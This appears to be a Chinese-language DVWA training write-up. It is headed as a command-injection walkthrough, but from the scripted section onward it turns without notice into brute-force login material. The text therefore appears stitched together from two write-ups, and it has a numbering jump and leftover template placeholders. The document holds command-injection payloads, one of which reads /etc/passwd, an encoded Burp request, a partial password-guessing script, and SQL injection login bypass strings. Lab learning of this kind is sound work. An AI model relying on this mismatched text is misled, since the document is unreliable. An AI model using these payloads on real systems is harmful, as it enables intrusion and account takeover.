# DVWA Command Injection Low Writeup

## 1. 目标
通过ping一台设备，用户输入ip地址，后端把它交给系统执行。
如果用户输入的内容带有特殊字符，而后端又没有进行任何过滤，产生安全风险。

## 2. 基本信息

| 项目   | 内容                                     |
| ---- | -------------------------------------- |
| 靶场   | DVWA (Damn Vulnerable Web Application) |
| 模块   | Command Injection（命令注入）                |
| 安全等级 | Low                                    |
| 靶机环境 | CentOS 7 + Apache + PHP 5.4 + MariaDB  |
| 测试工具 | Burp Suite、Firefox                     |
| 测试日期 | 2026-12-10                             |

## 3. 环境准备
- 靶机 IP：`192.168.73.135`
- DVWA 访问地址：`http://192.168.73.135/DVWA`
- DVWA Security 设为 `Low`
- 浏览器代理指向 Burp：`127.0.0.1:8080`
- URL：`http://192.168.73.135/DVWA/vulnerabilities/exec/`
- 工具：浏览器、Burp Suite、Python requests
- 登录状态：已登录 DVWA，security level=low

## 4. 观察与信息收集
- 表单字段：`ip`、`Submit`
- 请求方法：POST
- 请求带 Cookie：`PHPSESSID="f05oqu0b5hbhsnba5r94mvlqd5"`、`security=low`
- 正常输入ip地址`127.0.0.1` 提交：页面下面有回显，pre标签，打印4条ping记录
- 不正常输入：`127.0.0.1;whoami` 提交：ping回显下面多了一行——**当前 Web 进程的用户名**（一般是 `apache` 或 `www-data`）。


## 5. 复现步骤

### 5.1手工探测
1. 浏览器访问 DVWA → 点左侧 **Common Injection**
2. 正常输入 `127.0.0.1` 点 Submit，看到页面下面有回显，pre标签，打印4条ping记录
3. 再输入不正常的处理过的字符：
```bash
127.0.0.1;whoami
```

会发现ping 结果下面多了一行——**当前 Web 进程的用户名**（一般是 `apache` 或 `www-data`）。

4. 换不同的payload试，感受不同之处
```bash
127.0.0.1;id
127.0.0.1;uname -a
127.0.0.1;cat /etc/passwd

127.0.0.1|whoami

127.0.0.1||whoami

127.0.0.1&whoami

127.0.0.1&&whoami
```

到这一步我们已经**拿到服务器任意命令执行**了。


### 5.2 Burp Suite实现
#### 5.2.1 Burp 抓包
1. 浏览器代理开到 Burp，输入框随便填 `127.0.0.1` 提交
2. Proxy 里开抓包，抓到 `POST /DVWA/vulnerabilities/exec/` 请求，右键 → **Send to Repeater**
3. Repeater 里改 body 里的 `ip` 参数：
```bash
ip=127.0.0.1%3bwhoami&Submit=Submit
```
（`%3b` 就是分号的 URL 编码）
4. Send，看右侧响应里的 `<pre>` 标签内容


### 5.3 脚本复现，Python PoC 实现
1. 浏览器登录 DVWA，设 security=low；
2. F12 抓请求，记录 URL、 表单参数、Cookie；
3. 手动输入，观察页面变化；
4. 写 solve.py 复现，输出：
   [+] 成功! 用户名=admin 密码=admin
5. 关键代码：
```python
# COOKIE 的参数中间不要有空格，多个参数间用分号；隔开
COOKIE = 'PHPSESSID=5hec33rjdbbjh4d6pbm10imae5; security=low'
USERNAME = 'admin'
PASSWORDS = 'passwords.txt'

params = {"username": USERNAME, "password": password, "Login": "Login"}
r = requests.get(TARGET, params=params, headers=headers)
if "Welcome to the password protected area" in r.text:
   print("found:", pwd)
```
6. 运行脚本，密码password命中。
```bash
[-] 失败:1:123456
[+] 成功:admin：password
```



### 6.4 四等级对比
（Low/Medium/High/Impossible 源码 + 绕过/防御）



## 7. 漏洞原理及源码分析
为什么这样能成功？涉及什么漏洞/机制？（贴对应 source/xxx.php 关键代码，逐条指出缺陷）
解释**为什么能成功**：
- 服务端对每次登录请求独立校验，无失败计数；
- 无速率限制、无账户锁定、无验证码；
- 失败响应稳定，攻击者可自动判断成功/失败；
- 口令空间小（弱口令），字典可覆盖。


Low 等级源码（`vulnerabilities/brute/source/low.php`）核心逻辑：
```php
$user = $_GET['username'];
$pass = $_GET['password'];
$query = "SELECT * FROM users WHERE user = '$user' AND password = '$pass';";
$result = mysqli_query($GLOBALS["___mysqli_ston"], $query);
```
存在的问题：
1. **无频率限制**：可无限次尝试，字典多大就跑多少次。
2. **无验证码**：无法区分人机。
3. **无 Token**：请求可直接重放。
4. **参数拼接 SQL**：还存在 SQL 注入，可用 `admin' --` 或 `' OR '1'='1` 直接绕过登录。

## 8. 危害说明
（对业务的实际影响）
- 弱口令账户可被直接接管
- 结合社工字典可大幅提高命中率
- 若为管理员账户，可导致整站失陷


## 9. 修复建议（防御方案）
（对应 impossible.php 的做法，列出 3~5 条）
限速、锁定、验证码、强口令、日志告警、服务端校验等
写**怎么修，为什么有效**：
- 强口令策略：增大口令空间，字典失效；
- 登录失败限速：如每 IP 每分钟 5 次，拖慢爆破；
- 账户锁定/指数退避：连续失败后锁定或延迟；
- 验证码：增加自动化成本；
- 统一错误提示：防用户名枚举；
- 日志与告警：多次失败触发告警；
- 多因素认证：即使密码泄露也难登录。

1. **增加失败次数限制**：同一账号/IP 连续失败 N 次后锁定一段时间。
2. **引入验证码**：失败若干次后强制人机校验。
3. **加入 CSRF Token**：每次请求携带一次性 Token，防止重放。
4. **使用参数化查询**：PDO 预处理，杜绝 SQL 注入绕过。
5. **强制强口令策略**：禁止弱口令注册/设置。

## 10. 复盘与坑
写**你卡在哪、学到什么**：

- 坑 1：Cookie 没带 `security=low`，一直返回登录页；
    
- 坑 2：成功关键字一开始找错，失败页也有类似文字；
    
- 学到：先手动确认成功/失败差异，再写脚本；
    
- 下次改进：先跑单密码打印响应，再跑全字典。


